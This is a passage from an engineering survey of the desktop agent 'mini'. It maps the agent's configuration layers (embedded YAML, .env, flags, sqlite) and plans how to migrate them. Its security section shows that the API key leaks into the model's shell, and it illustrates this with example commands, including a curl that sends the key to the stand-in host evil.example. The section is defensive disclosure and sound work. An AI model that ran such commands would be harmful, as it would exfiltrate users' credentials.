# Where mini's configuration lives, and where it should go

> **Status 2026-12-16 (GUI-only).** The one-shot CLI (`-p/--print`, `-y/--yolo`,
> `-t/--task`, `-r/--resume`, `-o/--output` at run time, `--exit-immediately`, `--goal`),
> the print front end and its slash commands were retired. `mini` now opens the desktop
> window; actions live in its menus and chords (Run ▸ Mode with Alt+1/2/3, View ▸ Show
> thinking, Help ▸ Menus and keyboard shortcuts with ⌘/, Session ▸ Memory, Run ▸ Compact
> now with Alt+4, the platform's shortcut modifier + Enter (⌘ on macOS, Ctrl elsewhere) for a newline, Run ▸ Quit / Session ▸ End session) and are
> documented by `mini help` (`help/topics.go`) and `README.md`. Terminal `mini config`
> and `mini sessions` remain for maintenance, including `mini sessions export -o FILE`.
> Passages below that describe printing, headless runs, typed command words or the old
> flags are historical design rationale, not behaviour that ships; the specific ones
> are marked where they occur.
> In particular §§3, 7, 8.3, 9.7 and 11.3 still cite the retired per-run flags and command words.

Survey of every setting mini reads, its current storage, its scope, and its proposed
disposition. This is the planning document for "runtime-changeable configuration belongs
in the sqlite database", not a record of a change already made.

The goal it now serves is narrower and more demanding: **GUI-first operation as the
default mode, with settings managed in the window where possible.** §1–§7 are the survey
as written; **§8 is the review of it** — corrections to claims that did not survive
re-checking, the settings surface the survey never designed, and the reordering that
follows from making the window rather than the terminal the ordinary way to use mini.
Where §1–§7 and §8 disagree, §8 is right; **§10 is the authority** on the four
decisions now adopted — precedence, bootstrap variables, the deleted budgets, and the
rule that no `MINI_` variable reaches a tool call — and it supersedes anything below it
that predates them, including §8. §9 enumerates the environment layer those decisions
act on, and **§11 is the target architecture** those rules resolve into: no on-disk YAML,
the embedded file as defaults, `-c` and env above the database, and the database below them.
Where §11 and §10 disagree, §11 is the later word.

Line references are to the tree at commit `af77c0f`, which is where the GUI-first default, the setup pane and the tab-restore column all
became the code rather than a proposal. Re-verify a line number before quoting it into a
change: this document cites about a hundred of them, and a survey is only ever as current
as the commit it was read against.

## 1. There are four layers today, and they are not symmetric

| layer | artifact | written by | read by |
|---|---|---|---|
| system config | `config/configs/mini.yaml`, embedded (`config/config.go:17-18`), 241 lines / 13,577 B | nobody at runtime; replaced by `-c` specs | `buildConfig` (`cmd/mini/main.go:1134`) — **not** once per process: it runs at `:979`, again at `:1000` after the terminal wizard, and again at `:550` after the GUI one |
| global env file | `$MINI_GLOBAL_CONFIG_DIR`/`.env` (darwin: `~/Library/Application Support/mini/.env`, `config/dir.go:12-34`, darwin branch `:22`) | `setupWizard` (`main.go:1457`), `r.saveSetup` (`main.go:505`), `mini config set/unset/edit` (`cmd/mini/config.go`) | **indirectly**: `loadGlobalEnv` (`main.go:1306`) copies it into the process environment exactly once (`globalEnvOnce`, `:1302`), and consumers read `os.Getenv` |
| CLI flags | argv (`parseFlags`, `main.go:157-196`) | the user, per invocation | merged into the config map as `config.Unset`-padded overrides (`:1154-1168`) |
| sqlite | `~/.mini/sessions.db`, table `settings` (`session/settings.go`) | `ui/prefs.go`, `session/gc.go` (`SetGCConfig`) | `applyConcurrency` (`main.go:1236`), both front ends' sticky state |

The resolution order for a model key is **flag > later `-c` specs > merged YAML >
earlier `-c` specs > env > hardcoded default**. Flags and later `-c` specs win because
`config.Merge` puts overrides last (`main.go:1168`). The base layer beneath it is now unconditional
(`c0d3ffd`) and the environment is a tier rather than a `def` argument (`af77c0f`), so
part of this ladder is live code; what is still only prose is marked in §11.4.

The order is not the clean total chain it first looks like, and three qualifications have
to travel with it:

- **`-c` is argv-order, not a tier.** Key=value specs merge in the order they appear
  (`main.go:1141-1150`; `config/config.go:25-27`, "later values win"), so a spec written
  *before* the config name loses to it. Measured on this tree: `{mini,
  agent.context_window=7}` yields 7, while `{agent.context_window=7, mini}` yields 262144.
  "`-c` beats the file" is true of trailing specs only.
- **env is not always the fallback.** It is the `def` argument for most model keys
  (`model/sushi.go:102-107`, `config/get.go:36-39`), but
  `MINI_MODEL_RETRY_STOP_AFTER_ATTEMPT` was a separate fallback consulted *after* the
  config value (`model/sushi.go:129-137`) — that channel and the four like it in
  `NewSushi` are deleted as of `5ca5fe5`, and the environment reaches a client only
  through the tier below, and the env-only keys sit **above** the YAML
  layer entirely: `MINI_CONFIG_PATH` chooses which file loads **when no `-c` was given** (`main.go:1209`, `:1136-1138`),
  `MINI_CONFIG_DIR` chooses where it is found (`config/config.go:63`), and
  `MINI_CONFIGURED` short-circuits first-run setup against the merged config (`main.go:1411`)
  — plus `MINI_SILENT_STARTUP` (`:1333`), the two global limits (`model/stats.go:33-34`)
  and `MINI_DEBUG_LAYOUT` (`ui/fyneview.go:28`, read at package init). Anything that claims
  to be a precedence table has to place these outside it.
- **`agent.context_window` has a tier of its own.** Server discovery outranks the merged
  config *including* an explicit `-c` or flag value (`host/host.go:386-397` →
  `model/info.go:212-216`). §3's row for it already says so; §1's blanket sentence used
  to contradict that row.

`max_concurrent_requests` is the one setting that already follows the rule this document
proposes — stored setting < explicit config, with the reason written down at
`main.go:1243-1248`: a script that passes `-c model.max_concurrent_requests=1` means it for
this run, and a remembered preference must not freeze that out.

It is worth being exact about what that does to the chain, because an earlier draft called
it an inversion. Under the adopted order (§10) it is neither the same slot nor an
inversion: env vars rank **above** the stored tiers, and the shipped YAML ranks **below**
them, so the stored value sits between the two rather than inheriting env's rank. What
survives of the original observation is the shape of the rule — a declared value beats a
remembered one, and a remembered one beats a shipped default — which is exactly what
`applyConcurrency` resolves today at `main.go:1237-1248`, and the only key that does not
need changing is the one that already got it right.

**The corollary that decides how to do this safely.** The one setting that already
follows the proposed rule keeps its YAML key **deliberately absent** from the shipped
file, and says why at `main.go:1221-1224`: a shipped value would outrank the stored
preference forever, and the setting would become write-only. `gc.keep_per_project`, `gc.idle_days` and
`max_concurrent_requests` are all absent from `mini.yaml`. Only the last is absent *for
this reason*: `session/gc.go:29-32` gives a different and independently sufficient one
("interface state that must outlive a run", settable without a restart). The outranking
argument binds any key that has a config counterpart, which is what makes it the rule
rather than a local comment. So a key whose home becomes the database must **not** gain a value in the embedded
file — the file keeps its role as the override mechanism (`-c`, `-m`, `--url`), not as the
place that quietly answers first. Every row in §3 marked *DB system default* carries that
obligation with it.

> **Superseded by §10.** That obligation existed only because a YAML value resolved
> *above* the stored one. The adopted precedence puts the embedded file at the bottom, as
> the system default, so a shipped value can no longer freeze out a preference and the key
> does not have to be deleted from `mini.yaml` for the setting to be writable. The rule to
> carry forward is the weaker and still-useful one: do not add a *new* shipped value for a
> key that is moving to the database, because a default that no stored value can beat is
> how a pane ends up write-only — but present-and-below is now harmless, and
> `context_window: 262144` sitting in the file is no longer a bug waiting to happen. And
> since §11.3 makes the file the *only* default source, the corollary inverts outright: the
> keys deliberately absent for this reason (`max_concurrent_requests`, `gc.*`) must now
> **gain** shipped values, or their defaults have no home at all.
>
> **Closed in `d08ef8f` for `max_concurrent_requests`**, which shipped its 4 and left the
> allow-list. `gc.*` stays store-side for now: those knobs are read by the collector
> through `GCConfigFor`, not through the config map, so they have no path into the file
> until retention is expressed as settings — a real gap, and the only one left here.
>
> One trap the closing move exposed, and it generalises. The stored row was named
> `max_concurrent_requests`, and the dotted-key contract means an undotted name is *not*
> configuration — so the row the settings tier exists to serve would have been skipped by
> it, silently, with a green suite. A settings key that must reach the merged map is
> spelled as its config path, and the test proving it now resolves through `buildConfig`
> rather than handing a resolver a literal map.

**The two rules to carry forward, then, are not "YAML out, database in".** They are:
the database is where a *remembered* value lives, and YAML/`-c`/flags remain where a
*declared* value lives. Everything below is an argument about which of the two each key
is. What the change does away with is `.env` as a third thing that is neither — a
cleartext file that turns itself into the process environment and then leaks into
prompts, trajectories, and the model's shell (§5).

**The fifth thing the table misses is which front end is the default.** As of this
writing, a bare `mini` on a desktop opens a window with **no conversation**: `openPrimary
:= o.printMode || o.task != "" || o.resume.present` (`main.go:303`) decides whether the
invocation names one, and `buildRun` stops before `host.Open` when it does not (`:1052`).
The first-run provider question moved from the terminal into a window pane
(`ui/setup.go`), reachable later from the Session menu. So the CLI-flag row above is no
longer "the user, per invocation" in the general case — it is the *script and override*
path, and the GUI is the ordinary one. That is the reason this document's dispositions
need a writer named per row (§8.3), and the reason §7's ordering has to change: a plan
whose only user-facing management tool is a subcommand is a plan for a terminal tool.

## 2. Two facts that decide most of the dispositions

**Bulk vs knobs.** The shipped YAML contains **six** behavioural keys
(`agent.max_parallel_calls`, `context_window`, `compact_threshold_ratio`,
`compact_keep_tokens`, `compact_summary_max_tokens`, `mode`) plus a 5-entry
`environment.env` map — 16 leaves in all, the 16th being the dead
`model.model_kwargs.drop_params` (§6.8). The rest is prompt text, and it is most of the
file. Parsed with the repo's own `yaml.v3`, the values are: `agent.system_template`
137 lines / **7,546 B**, `model.observation_template` **1,585 B**,
`model.format_error_template` **881 B**, `model.instance_template` 10 B — about
**10,022 B of 13,577 B, roughly 74%**. (An earlier draft quoted 7,957 / 1,704 / 936:
those are the *YAML source spans*, which include the block-scalar markers and the two
spaces of indentation on 137 lines. If you measure a template by cutting its lines out
of the file you will overstate it by 5% every time, and the error grows with the indent.)
So "move configuration into the database" moves a dozen small values — call it 1.6 KB of
the file's non-prompt 3.5 KB — and not the centre of mass. It also bounds what any GUI
settings pane can ever show: three quarters of this file is text a human edits as a diff,
and §8.3 keeps it that way.

**Prompts are already per-session in the database.** A session's first turn stores the
*rendered* system and instance prompts as **two** rows — `seq=1 role=system`,
`seq=2 role=user`, because `addMessages` records one message per row
(`agent/agent.go:1386-1394` → `session/turns.go:32`) — and a resume replays them
(`agent/agent.go:1461-1475`) rather than re-rendering — which is why "the stored system
prompt wins even if the config changed underneath it" (`host/host.go`) is already true.
So the database is not a foreign home for prompt text; it is already where the
authoritative copy for a live conversation lives. The YAML is the *factory default*
that seeds it.

## 3. Disposition table

Scope means what a change would affect if the user changed it in a running GUI:
**system** = every future session in every window; **session** = one conversation;
**process** = this run only.

| key | today | effect | scope today | disposition |
|---|---|---|---|---|
| `agent.mode` | YAML `confirm`; runtime-mutated by `/y /c /u` (`ui/slash.go:13,51`; `/u` → human is a third mutator), never persisted | whether each command batch asks a human | session, reset every start | **DB global default + DB project-scoped row** (`bbfe4df` supplies both scopes), and **deliberately not persisted per conversation** — see §11.5. The one key that is already mutated mid-run and already lost on quit, which is the correct behaviour for it: what the human says with `/y` is a statement about *this* run, derived and transient, not a setting to remember. "start in yolo" is a preference the user expresses with a flag every single time |
| `agent.whitelist_actions` | YAML absent (nil) | regexes letting commands skip confirmation | session; compiled once (`ui/interactive.go:25`) | **DB system + per-session, with a recompile hook.** See §6: editing it at runtime currently has no effect |
| `agent.read_allow` / `agent.read_deny` | YAML `[]` for both | paths the `read` tool may or may not open; `~` expanded, relative entries resolved against the working directory, matched after symlinks are resolved | session; compiled at `host.Open` into `Loop.Paths` (`model/permissions.go`) | **same shape as `whitelist_actions`**: a list the human edits in config, and the obvious next step is a `project_settings` row so "always allow this directory for this project" is one prompt rather than one file edit. Nothing enforces these against bash yet (docs/read-tool-survey.md §8, item 3) |
| `agent.read_outside_workspace` | YAML `ask` | verdict for a `read` of a file in none of the above: `allow`, `ask` (prompt in confirm mode) or `deny` | session, compiled with the lists | **stays in config.** A bad value is a startup error, not a silently-open gate — the `agent.mode` rule, applied to a second permission key |
| `agent.confirm_exit` | YAML absent (true) | whether end-of-run asks | process (`--exit-immediately`) | **stays declared.** A scripting flag for scripts |
| `agent.max_parallel_calls` | YAML `0`→4 | concurrent tool calls per batch | session, read per step | **DB system default**; `-c`/flag override above it, shipped YAML below it (§10). The key stays in the file — the old obligation to delete it is lifted |
| `agent.context_window` | YAML `262144`, which is currently a **no-op**: `model.DefaultContextWindow` is the same number (`model/info.go:42`). Server discovery is consulted *first*, not as an overwrite (`host/host.go:386-397` → `model/info.go:212-216`) | compaction trigger, GUI stats | session (resolved) | **DB system fallback**, and the resolved value already belongs to the session row. Keep server-first |
| `agent.compact_threshold_ratio` / `compact_keep_tokens` / `compact_summary_max_tokens` / `compact_enabled` | YAML 0.9 / 40000 / 16384 / absent-true | when and how compaction fires | session, consulted per step | **DB system defaults**; `compact_enabled` also per-session (pausing compaction for one long-lived conversation is a real act) |
| `agent.max_consecutive_format_errors` | YAML absent (3) | the breaker that hands a stuck session to the human | session | **DB system default** |
| `agent.output_path` | YAML absent; `-o` per run; deleted for children | where a trajectory is written | process/session | **stays declared.** A filename for this run, not a preference |
| `agent.system_template`, `instance_template`, `model.observation_template`, `model.format_error_template` | YAML block scalars (10.0 KB parsed, 74% of the file -- see section 2) | the model's instructions and its observation/error shapes | session (snapshotted into turns on first run) | **stays in YAML as the factory default; add an optional DB override** (`prompt.<name>` in `settings`) for users who customize. Do not make prompt text *only* reachable in a DB row: it must stay diffable, and it must stay embeddable so a fresh install works with an empty database |
| `environment.env` (PAGER, MANPAGER, LESS, PIP_PROGRESS_BAR, TQDM_DISABLE) | YAML map | the shell environment for every command | session | **stays in YAML.** It is a policy bundle, correct to review as text. DB override per-key is optional, not required |
| `environment.cwd`, `environment.timeout` | YAML absent (cwd / `env.DefaultTimeout`) | command working dir, command deadline | session | `timeout` → **DB system default** (a machine-speed preference). `cwd` stays per-session (it *is* the session row's `workdir`) |
| `model.model_name`, `model.base_url` | `.env` (real file: `MINI_MODEL_NAME='beamster/qwen'`) or `-m`/`--url` | which model, which server | **system, and persistent** — re-read per `NewSushi` (per tab/subagent) *and* written durably by both wizards, which also re-merge it into the live config (`main.go:505-556`, `:550`). Note the env name this document had never written down: `MINI_BASE_URL`, read at `model/sushi.go:97` and written by both wizards | **DB system, and this is the headline move.** Already re-read at session-open granularity, so a DB value picks up on the next tab with no restart. `-m`/`--url` remain overrides; note `sessions.model` is *not* in the way — it is written once at `Create` (`host/host.go:551`) and read only by the export (`session/export.go:42`), a record rather than a setting |
| `model.api_key` | `.env` cleartext + process env + every child command | `Authorization: Bearer` | **system, and persistent** — the GUI wizard writes it to `.env` *and* `os.Setenv`s it in this process (`main.go:514,527`), so it reaches every shell the window then runs, immediately (§8.1) | **DB, and out of the environment entirely.** §5 explains why this is the most urgent item in the table |
| `model.reasoning_effort` | YAML absent / `MINI_THINKING` (never written) / `--thinking` | thinking depth sent to server | per `NewSushi`, i.e. per tab — the same mechanism the row above calls re-read-per-client, not per process | **DB system.** Note §6: three unrelated things are called "thinking" today |
| `model.max_tokens` | YAML absent / `--max-tokens` (no env counterpart) | per-response cap | per `NewSushi`, i.e. per tab | **DB system default** |
| `model.retry_stop_after_attempt` | YAML absent / `MINI_MODEL_RETRY_STOP_AFTER_ATTEMPT` / default 10 | retry budget | **per client, not per call**: the config key is captured at `sushi.go:107`; only the *env* fallback re-reads per call (`retryMax()`, `:129-137`, called `:185,248`), so a DB value cannot take effect per call without touching `NewSushi` | **DB system** |
| `model.temperature`, `model.parallel_tool_calls`, `model.pricing.*` | YAML absent | sampling, tool behaviour, cost display | session | **DB system default + per-session snapshot.** Pricing in particular is a property of *the endpoint*, so it should be stored keyed by endpoint, not globally |
| `model.max_concurrent_requests` | **DB row + shipped default**, resolved by the tiers (`d08ef8f`); read at startup by `applyConcurrency` | gate limit | process, applied at startup | **storage and resolution correct as of `d08ef8f`** — shipped default, stored setting and `-c` all rank as rule 1 says, verified live with attribution. Still owed a pane row (`mini config set` is the only writer today) and a re-apply path, because `model.DefaultGate` is a process-global singleton: for this key “runtime” honestly means *next start*, and a pane that promises otherwise is lying |
| `gc.keep_per_project`, `gc.idle_days` | **already DB** (`session/gc.go:45-46`) | collection policy | system | **already correct.** The precedent to copy, including `-save` |
| `thinking_shown`, `window_width`, `window_height` | **already DB** (`ui/prefs.go:52-54`) | GUI state | system | **already correct.** Absence ≠ false is the rule to keep (`ui/prefs.go:21-28`) |
| which tabs were open | **already DB** (`sessions.shown_order`) | window restore | global, and **not per-window** | **wrong today, and it is a GUI-first bug**: each window writes `1..n` into one shared column (`ui/shell.go:263`) and `Shown()` filters on nothing at all — no window, process, or project (`session/store.go:851-857`) — so two windows restore each other's tabs and duplicate positions. Needs a window identity, which is a cheap additive `ALTER` (unlike §8.2's key problem) |
| `model.model_kwargs.drop_params` | YAML | **nothing — dead** | — | **delete** (§6) |

## 4. What cannot move, and why

- `MINI_GLOBAL_CONFIG_DIR` (`config/dir.go:13`) selects *which* `.env` is read, so
  nothing can be configured before it. It must stay a real environment variable — and under
  §11 it stops existing with the file, which is the cleaner answer: the reason it cannot
  move into the database is that it locates a file the database is replacing.
- `MINI_STATE_DIR` (`config/dir.go:48`) / `HOME` decide where the database *is*, so
  they cannot live in it. Today `.env` can still supply `MINI_STATE_DIR`, because
  `loadGlobalEnv` (`main.go:977`) runs before `session.Open` (`:1013`) — proved in §9.7,
  along with the fact that `mini sessions` does not honour it and so opens a *different*
  database. §11 collapses this to one step: with the file gone, `MINI_STATE_DIR` is a real
  environment variable or nothing, and the two-entry-point disagreement disappears with the
  thing it disagreed about.
- Fyne's own `FYNE_*` variables are partly out of reach, and the split is worth knowing
  because it is not the one this document first assumed. `FYNE_THEME` and the three font
  variables are consumed inside `app.New()` (`main.go:295`) and are genuinely before any
  mini state exists. But `FYNE_SCALE` and `FYNE_DISABLE_DPI_DETECTION` are read at
  *window creation*, which is after `loadGlobalEnv` (`main.go:977`) — so a `.env` value
  can reach them today, and deleting the loader would take that away. Leave them out of
  the migration either way; just do not claim the boundary is `app.New()`.
- **The config merge runs before the store is open, so today the merged map cannot hold
  a stored value.** `buildConfig` is `main.go:979`; `session.Open` is `:1013`. That
  ordering, not a precedence argument, is why `applyConcurrency` exists as a separate
  resolver run afterwards (`:1023`) — and it is the fork in the road that §8.2 has to
  settle before any key moves. The seam for the cheap option already exists: `buildConfig`
  is called a third time after each wizard (`:550`, `:1000`), so re-merging is an
  established act rather than a new mechanism.
- **Single connection.** `db.SetMaxOpenConns(1)` (`store.go:227`) because pool
  connections desync the WAL header, with `busy_timeout(30000)` and `_txlock=immediate`.
  A settings read can therefore queue behind an agent turn's write, which is exactly why
  every `settings` call is bounded by `settingTimeout = 2 * time.Second`
  (`session/settings.go:32`). Any new hot-read path must keep that discipline and
  tolerate `ok=false` — a preference is a nicety and must never hang a window.

  **The bound is per call, not per save**, and that distinction is the difference between
  a working toggle and a frozen window. `saveStickyState` (`ui/shell.go:506`) already
  chains up to three `SetSetting` calls from a menu callback, and the comment at
  `toggleThinking` (`ui/shell.go:535-538`) justifies it: "the worst a locked database can
  cost is a slow keystroke rather than a hung window." That is true of *one* upsert. A
  settings pane that saves a dozen keys the same way is a dozen sequential 2 s caps on
  the Fyne event thread — up to half a minute behind another process's 30 s write lock,
  which is not a slow keystroke but a dead window. Save a pane's worth in one transaction
  (`SetGCConfig` at `session/gc.go:99-106` is the closest thing to a batch writer today,
  and it is itself two calls), or write it off the canvas goroutine.
- **No schema version.** `PRAGMA user_version` is 0; migrations are idempotent additive
  helpers (`migrateSessionOwner`, `migrateJobKeys`, `migrateSessionLineage`,
  `migrateSessionShown`), and `store.go:36` records the agreement that the first
  *breaking* change introduces versioning. A settings-only migration stays in the cheap
  regime; anything that reshapes tables does not get to be silent about it.
- **"Runtime-changeable" means two different things here, and the difference is
  mechanical.** `max_concurrent_requests` is applied to `model.DefaultGate`, a
  process-global singleton (`main.go:1249`), so for it "runtime" can only ever mean
  *between runs* — nothing re-reads the key while a run is live. `NewSushi` and
  `ConfigFromMap` run per `Open`, so provider and agent values genuinely take effect on
  the next tab. Any pane that promises "change it and it applies" has to say which of the
  two it means per key; for the gate, the honest answer is "next session", said out loud.
- **Adding a stored key is free; adding a column is not — and adding a *scoped* key is
  neither, because it moves the primary key.** A new `settings` row needs no
  migration at all — the explicit reason for the row-per-key shape
  (`session/settings.go:18-23`). A new *column* on `sessions` means editing the schema
  const **and** `sessionColumns` (`store.go:531`) **and** `scanSession` (`:533-545`) in
  the same order — the comment calls that pairing "the whole contract" — plus an
  `ALTER TABLE` for existing databases, and any index must be created *in the migration*
  rather than in the const, because an index over a column a legacy database lacks fails
  the whole multi-statement exec (`store.go:106-111`, `:328-329`). Per-session state
  therefore belongs in `settings` with a scope, not in new `sessions` columns — with one
  correction, which §7 step 3 used to get wrong: `settings.key` is a single-column
  `PRIMARY KEY` (`store.go:113`), and SQLite cannot alter a primary key. Adding
  `scope`/`session_id` to *that* table means create-copy-drop-rename, which is a table
  rebuild: it breaks the deliberate ALTER-only policy recorded at `store.go:292`, and it is
  precisely the "first breaking change" that `store.go:36` says must introduce
  `PRAGMA user_version` (verified `0` on the live database). A **parallel**
  `session_settings` table is genuinely additive and costs nothing. Pick that, or drop
  per-session scope — but do not call a rebuild cheap because the table is small.
- **Where the read happens is the hot-reload granularity.** `NewSushi` is called per
  session open (`host/host.go:774`) — strictly, per open that does not bring its own
  client: `modelClientOf` builds one only when `spec.Model == nil` (`host/host.go:385-386`),
  so a caller passing a client, or a `ChildModel`, skips the read entirely, so a DB-backed model name/URL/key takes effect on
  the next tab without a restart — which is the right unit for a "provider" setting.
  `ConfigFromMap` is likewise per `Open`, so agent knobs behave the same. Nothing is
  read per turn today, and per-turn reads would be the wrong design (a mid-turn change
  to a compaction threshold is a way to make a run irreproducible).

## 5. Security findings that argue for the move

**The credential is currently disclosed to the model's own shell.** `loadGlobalEnvNow`
(`main.go:1310-1321`) copies every `.env` key into the process environment, and
`env.Local.Execute` builds the interpreter's environment as
`expand.ListEnviron(append(os.Environ(), l.envList()...))` (`env/local.go:167`) —
the full process environment, **unfiltered**. Verified empirically against this tree:
with `MINI_API_KEY` set in the environment, the tool command `echo "$MINI_API_KEY"`
returns the value, and `env | grep -c '^MINI_API_KEY='` returns `1`. So a model that
runs `env`, or `curl -H "auth: $MINI_API_KEY" evil.example`, or writes a file, has the
credential in hand. The name-based redaction added at `env/env.go:138-149` guards the
*prompt template* path only; it does not cover the shell. It has exactly one caller,
`TemplateVars` (`env/env.go:127`), and there is no other filtering of `os.Environ`
anywhere in the tree.

Three things sharpen this from "finding" to "the reason to do the move first":

- **It is reproduced, not inferred.** Driving `env.Local.Execute` with a sentinel value:
  `echo "$MINI_API_KEY"` prints it; `env | grep -c '^MINI_API_KEY='` returns 1;
  `printenv` shows it in a *real child process* (`env/exec_unix.go:68` feeds `cmd.Env`
  from the interpreter's environment, so this is not merely shell expansion); and
  `printf '%s' "$MINI_API_KEY" > leaked.txt` writes it to a file the model chose.
- **Detached background jobs leak it too, on a separate path.** `job/local.go:377`
  goes the same way, and `:566` hands back a bare `&env.Local{Timeout: -1}` whose
  environment is pure `os.Environ()`. A fix scoped to the interactive shell would miss it.
- **The GUI wizard made it worse, deliberately.** `r.saveSetup` (`main.go:505-545`) writes
  `MINI_API_KEY` into `.env` *and* `os.Setenv`s it into the live process (`:514`, `:527`),
  because the merged config reads from there and the window is about to open a session with
  it. At HEAD nothing wrote `MINI_API_KEY` at all. So a key typed into the new setup pane
  reaches every shell that same process runs, with no restart and no `.env` round-trip. The
  comment explains why the in-process export is necessary for a name and a URL; for a
  credential it is the leak, shipped early. Step 1 of the order at the end of this document
  therefore has to take the key off the `os.Setenv` path even if the rest of the wizard
  still writes `.env` — see §8.1.

Reading the key from the database inside `NewSushi`, and never exporting it, removes
this at the root. It also removes the second and third copies: cleartext in a file, and
the `base_url`/prompt-rendered values that end up in `0644` trajectory files
(`agent/agent.go:2306`, `session/export.go:108`). Both modes confirmed live;
`configDump` does omit the key itself (`model/sushi.go:551`), so the trajectories carry
`base_url` rather than the credential, which is the one piece of good news here. Two
siblings this document had not counted are also world-readable: the run log
(`main.go:1353`, `0o644`) and everything under `~/.mini/trajectories/`.

For proportion: on the machine this survey ran on, `.env` holds only `MINI_MODEL_NAME` and
`MINI_CONFIGURED` — no key, because the local server does not ask for one. The exposure is
latent here and live for anybody who points mini at a hosted endpoint, which is exactly
what the setup pane invites them to do.

> **Status after `b5c5f25`: the mechanism this section describes is gone.** There is no
> longer a loader copying a file into the process environment, the setup pane writes the
> credential to a `0600` settings row, and `saveSetup` no longer exports it into the
> process at all — which also means it can no longer be exported into a test process and
> leak into the ones that follow. What remains of the disclosure is one layer down and
> still open: a `MINI_` variable the human exports themselves is a declared value under
> rule 1, it is still inherited by `env/local.go:167`, and the prefix filter that would
> stop it is §10.5. The trajectory and run-log modes are also unchanged.

**A secret in the database additionally requires fixing the database's file mode.**
`~/.mini` is `drwx------` but `sessions.db`, `-wal` and `-shm` are all `-rw-r--r--`
(verified live), and `session.Open` never sets a mode — so the file that would hold the
key is world-readable, protected only by its parent directory and by nothing at all in
a backup or support-bundle copy. The `.env` it replaces is `0600`. `session.Open` must
`chmod` the db and its WAL siblings to `0600` before this migration is called done.
Verified live: `sessions.db` (84 MB), `-wal` and `-shm` are all `0644`, and `grep Chmod`
returns zero hits in the entire tree — there is no mode-setting code to extend, only to
write.
And `config.writeLines` (`dotenv.go:110-118`) passes `0600` to `WriteFile`, which only
applies on create — an existing `0644` `.env` is silently left world-readable. Worth
fixing regardless, since that file may outlive the migration.

## 6. Bugs and mismatches surfaced by this survey

1. **`MINI_API_KEY` reaches every command the model runs** (§5). Highest severity.
2. **`mini sessions` and `mini` can open different databases.** *Closed by `5baaf7f` — one `openStore()` for every entry point.* `sessionsScope`
   (`cmd/mini/sessions.go`) calls `config.SessionDB()` without `loadGlobalEnv()`, while
   `buildRun` calls it (`main.go:977`). A `MINI_STATE_DIR` set in `.env` therefore
   directs the GUI to one store and `mini sessions`/`rm`/`gc` to `~/.mini`. Any
   DB-backed config must call the loader first, in every entry point.
3. **Two settings are read and ignored.** **Closed by `acb4fc5` — both variables, the `Stats` limit fields, the `limitsRead` latch, `envFloat`/`envInt` and `Add`'s error return are deleted.** `MINI_GLOBAL_CALL_LIMIT` and
   `MINI_GLOBAL_COST_LIMIT` produce a limit error from `Stats.Add` (`model/stats.go:40-45`)
   that `model/sushi.go:190` discards; only the test double honours them. They are also
   latched once into the `GLOBAL_STATS` singleton, so they could not be changed live
   even if enforced. Either enforce them or delete them; a limit that silently does
   nothing is worse than no limit. It is also off by one: `nCalls++` happens at `:39` and
the test is `s.callLimit < s.nCalls+1` (`:43`), so a limit of 1 rejects the *first* call.
The comment two lines up claims the shape matches Python's `0 < limit < total`, and with
`total == nCalls` that shape would be `callLimit < nCalls` — the `+1` is what makes it
fire a call early. Fix the comparison at the same moment you decide whether to enforce.
4. **`max_concurrent_requests` has no *stored* writer.** *Reader and precedence fixed by `d08ef8f`; the only writer today is `mini config set`, and the pane row is still owed.* Read at `main.go:1238`, written
   by no production path — only `ui/prefs.go` and `session/gc.go` call `SetSetting`, and
   the live `settings` table proves it: it contains exactly `thinking_shown`,
   `window_width`, `window_height`. An earlier draft said the knob "cannot be turned except
   with `sqlite3`", which is wrong and undersells the bug: `main.go:1246` reads the config
   counterpart, so `-c model.max_concurrent_requests=4` turns it fine, and the absent YAML
   entry is deliberate. What is missing is the half that *remembers* — so the setting can
   be written to the database and never read back anything a user chose.
5. **`whitelist_actions` cannot be changed at runtime, despite being mutable state.**
   Compiled once in `ui.New` (`ui/interactive.go:25`); `Cfg.Mode`, by contrast, is read
   per turn (`ui/interactive.go:46`). If the whitelist ever grows a GUI affordance, the
   compiled cache must be invalidated — and that affordance is a security decision, not
   a storage one.
6. **`mini config` cannot reach the database at all** *Closed by `b5c5f25` — the subcommand writes and reads rows now, and the file it could reach is retired.*, yet it is the documented way to
   "manage the global config file". `mini config set thinking_shown false` writes an
   environment variable no code reads. It also accepts arbitrary keys (`config.go:43-67`),
   so `.env` is an unrestricted environment injector — users keep `PATH`/`EDITOR`
   there. Two qualifications, both of which matter to the plan: the injector can only add
   variables **not already set** (`loadGlobalEnvNow` checks `os.LookupEnv` at
   `main.go:1317` and never overrides), so a `PATH` line in `.env` is silently ignored
   today — which means the promise in §7 that foreign keys there "should keep working"
   is already false for the common ones. And `mini config edit` reads `EDITOR` from the
   real environment (`config.go:87`) without loading `.env` at all, so a user's parked
   `EDITOR` works for one subcommand and not the other. A migration must not silently strand those.
7. **Three unrelated things are named "thinking"**: `MINI_THINKING`→`model.reasoning_effort`
   (what we ask the server for), `--thinking` (same, per run), and `thinking_shown`
   (whether the GUI displays it). Nothing connects them, and `MINI_THINKING` has no
   writer at all. Renaming is part of this work.
8. **Dead config**: `model.model_kwargs` / `.drop_params` (no reader anywhere;
   `model/sushi.go:543` writes a literal `{}` into every trajectory and prompt context,
   so the field reports an empty map even if a user fills it in), `run.task`
   (written by `-t` at `main.go:1155`, never read), `agent.resume` (only ever deleted,
   `host/spawn.go:551`), `optionalFloat`/`floatOrUnset` (helpers for a flag that no
   longer exists), and the retired `host.Process.LoadGlobalEnv` — a second
   implementation of the `.env` loader behind its own `sync.Once`, with no production
   caller.
9. **`compact_enabled` is documented in `mini.yaml` comments (`:13-14`) but absent from
   the file**, and **17** read keys have no YAML entry (an earlier draft said 15, and 16 is
   right only if you exclude the deliberately-absent `max_concurrent_requests`):
   `agent.{max_consecutive_format_errors, output_path, whitelist_actions, confirm_exit,
   compact_enabled}`, `model.{model_name, base_url, api_key, max_tokens, reasoning_effort,
   retry_stop_after_attempt, temperature, parallel_tool_calls, pricing.*,
   max_concurrent_requests}`, `environment.{cwd, timeout}`. `whitelist_actions` is
   comment-only-documented too (`mini.yaml:167`), so this item names one of its two
   instances. The file is not the complete surface it presents itself as. Under §11.3 this
   stops being a documentation complaint and becomes the work list: most of those 17 keys
   must gain a shipped default, and the few that must not are enumerated there, so the pass
   can be checked rather than eyeballed.
10. **`.env` duplicate-key asymmetry** *Closed by deletion in `b5c5f25`: `SetEnvValue`/`DeleteEnvValue` are gone, so there is no longer a setter that contradicts the reader.*: `SetEnvValue` replaces the *first* matching line
    and breaks (`dotenv.go:66-72`) while `LoadEnv` honours the *last* (`:34`), and
    `DeleteEnvValue` removes *all* matches (`:86-91`). A `.env` with a duplicated key
